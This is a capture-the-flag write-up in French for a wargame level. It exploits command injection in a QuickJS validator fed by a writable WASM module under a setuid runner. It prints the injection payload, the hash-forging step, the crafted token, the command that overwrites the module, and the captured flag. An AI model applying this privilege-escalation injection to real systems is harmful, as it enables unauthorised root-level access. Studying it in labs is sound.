# level10 — enzo (command injection via WASM → QuickJS)

## Cible
`enzo_runner` : binaire **setuid** qui se met en **flag10** (setresuid/setresgid,
setenv HOME) puis réimplémente en interne (pipe+fork+exec) le pipeline :
`wasmtime enzo.wasm | qjs validate.js`.
Le producteur (`wasmtime enzo.wasm`) imprime une ligne, consommée par
`qjs validate.js`.

**Levier :** `enzo.wasm` est **écrivable par level10** → on contrôle la ligne
envoyée à `validate.js`.

## Vulnérabilité
`validate.js` attend un token `v1:B:C` et, après validation, dispatche vers :

    std.popen(prefixe + B, 'r')     // prefixe = "logger -t appd " | "systemctl reload " | "ping -c1 "

`B` (2e champ du token) est **concaténé directement** dans une commande shell
exécutée en flag10 → **injection de commande**. Contraintes :
- `C` (3e champ) doit valoir `FNV-1a(B)` sur 8 hex (`_verify`) ;
- les 2 premiers hex de `C` choisissent le handler (clé de dispatch).

Donc `B` doit à la fois **injecter** et avoir un **hash** dont le préfixe tombe
sur un handler existant.

## Découverte
    # reverse de enzo_runner : setresuid/setresgid -> flag10, pipe+fork+dup2+execve (wasmtime, qjs)
    cat validate.js      # token v1:B:C, _verify (C = FNV-1a(B)), dispatch -> std.popen(prefixe + B)

## Exploitation
1. Choisir B = injection + un commentaire shell `#…` (octets libres pour piloter le hash) :

       B = ; cat /home/flag10/.flag >&2 #v

   (`;` casse hors de la commande prévue, `>&2` renvoie le flag sur stderr, `#v`
   commente le reste et ajuste le hash.)

2. Calculer C = FNV-1a(B) avec un mini-script QuickJS (`resources/h.js`, même
   `_hash` que validate.js) :

       printf '%s\n' '; cat /home/flag10/.flag >&2 #v' | qjs h.js
       # -> d08fc488   (prefixe "d0" -> handler systemctl)

   Token final : `v1:; cat /home/flag10/.flag >&2 #v:d08fc488`

3. Fabriquer `enzo.wasm` qui **imprime ce token sur stdout** (module WASI qui
   fait un `fd_write` sur le fd 1 ; source `resources/enzo.wat`), l'assembler et
   écraser le wasm cible :

       wat2wasm enzo.wat -o /opt/snowcrash/level10/enzo.wasm

4. Lancer le runner (exécute tout en flag10) :

       ./enzo_runner
       # -> Too few arguments.   (systemctl reload sans arg, sans effet)
       # -> g457ws0du8osi4t4tlea00cxe   (le flag, via cat ... >&2)
